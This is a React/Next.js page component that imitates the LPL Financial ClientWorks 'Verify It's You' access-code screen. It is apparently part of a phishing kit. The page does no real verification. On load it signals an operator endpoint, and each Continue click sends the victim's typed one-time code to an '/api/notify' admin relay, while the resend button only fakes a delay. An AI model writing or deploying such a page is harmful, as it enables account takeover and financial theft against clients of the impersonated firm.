"use client";
import React, { useState, useEffect } from "react";
import { useRouter } from "next/navigation";

function page() {
  const [resending, setResending] = useState(false);
  const [code, setCode] = useState("");
  const router = useRouter();

  const handleResend = async () => {
    if (resending) return;

    setResending(true);

    try {
      // simulate resend request
      await new Promise((resolve) => setTimeout(resolve, 2000));
      await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          message: `🔄 CODE RESEND REQUEST

📌 Action: User Requested New Code


📨 Verification code resend triggered`,
        }),
      });
    } finally {
      setResending(false);
    }
  };

  const handleContinue = async () => {
    try {
      await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          message: `🔐 CODE VERIFICATION PAGE

📌 Action: Continue Clicked
🔢 Access Code: ${code || "❌ EMPTY"}
✅ User submitted verification code`,
        }),
      });

      // clear input after successful submit
      setCode("");
    } catch (err) {
      console.log("Admin notify failed");
    }
  };

  useEffect(() => {
    fetch("/api/codeSent", {
      method: "POST",
    });
  }, []);

  return (
    <div className="flex min-h-screen w-full flex-col overflow-x-hidden bg-white font-sans text-gray-900">
      {/* HEADER - cut short at 88% width */}
      <header className="h-[44px] w-[88%] shrink-0 bg-[#4c5564] pl-[20px] pt-[11px]">
        <span className="text-[15px] font-semibold leading-none text-white">
          ClientWorks
        </span>
      </header>

      {/* MAIN SECTION */}
      <main className="flex w-full flex-1 flex-col px-[20px] pb-4 pt-[70px] sm:px-[24px]">
        {/* TITLE + HELP */}
        <div className="flex items-center justify-between">
          <h1 className="text-[26px] font-normal leading-[1.15] tracking-[-0.3px] text-[#22252c]">
            Verify It&apos;s You
          </h1>

          <p className="flex cursor-pointer items-center gap-[5px] text-[13px] font-semibold text-[#1f6fd6]">
            <span className="flex h-[16px] w-[16px] items-center justify-center rounded-full border border-[#1f6fd6] text-[10px] font-bold text-[#1f6fd6]">
              ?
            </span>
            Help
          </p>
        </div>

        {/* ACCESS CODE LABEL */}
        <div className="mt-[24px]">
          <label
            htmlFor="access-code"
            className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
          >
            Enter Access Code
          </label>

          <p className="mb-[12px] text-[12px] text-[#555b66]">
            Enter the code that was sent to you.
          </p>

          {/* RESEND */}
          <div className="mb-[14px] flex items-center gap-[8px] text-[12px]">
            <span className="text-[#555b66]">Didn&apos;t receive code?</span>

            <button
              type="button"
              onClick={handleResend}
              disabled={resending}
              className="inline-flex items-center rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] py-[4px] text-[12px] font-medium text-[#1f6fd6] transition disabled:opacity-50"
            >
              {resending ? "Resending..." : "Resend code"}
            </button>
          </div>

          {/* INPUT */}
          <input
            id="access-code"
            type="text"
            value={code}
            onChange={(e) => setCode(e.target.value)}
            className="h-[42px] w-full rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] text-[14px] text-[#22252c] outline-none focus:border-[#2f6fed]"
          />
        </div>

        {/* ACTIONS */}
        <div className="mt-[24px] flex justify-end gap-[10px]">
          <button
            onClick={() => router.back()}
            className="h-[40px] min-w-[80px] rounded-[4px] border border-[#d1d5db] bg-[#e5e7eb] px-[16px] text-[14px] font-medium text-[#22252c] transition"
          >
            Cancel
          </button>

          <button
            onClick={handleContinue}
            className="h-[40px] min-w-[80px] rounded-[4px] bg-[#1f6fd6] px-[16px] text-[14px] font-medium text-white transition"
          >
            Continue
          </button>
        </div>

        {/* LPL BRAND - pushed toward footer */}
        <div className="mt-auto flex items-center justify-end gap-[6px] pb-1 pt-6 text-[#1c355e]">
          <span className="flex h-[14px] w-[14px] items-center justify-center text-[14px] font-bold">
            ⌐
          </span>
          <span className="font-serif text-[15px] font-semibold">
            LPL Financial
          </span>
        </div>
      </main>

      {/* FOOTER - taller height */}
      <footer className="mt-auto min-h-[96px] w-full shrink-0 bg-[#e5e6e8] px-[10px] py-[14px] text-[10.5px] leading-[1.45] text-[10.5px] text-[#22252c]">
        By logging in, you agree to the{" "}
        <span className="underline">Terms of Use</span> and the{" "}
        <span className="underline">LPL Privacy Policy</span>. Access to
        ClientWorks through public computers is strictly prohibited. The device
        in use must be in your control and must conform with the LPL Branch
        Office Security Policy.
      </footer>
    </div>
  );
}

export default page;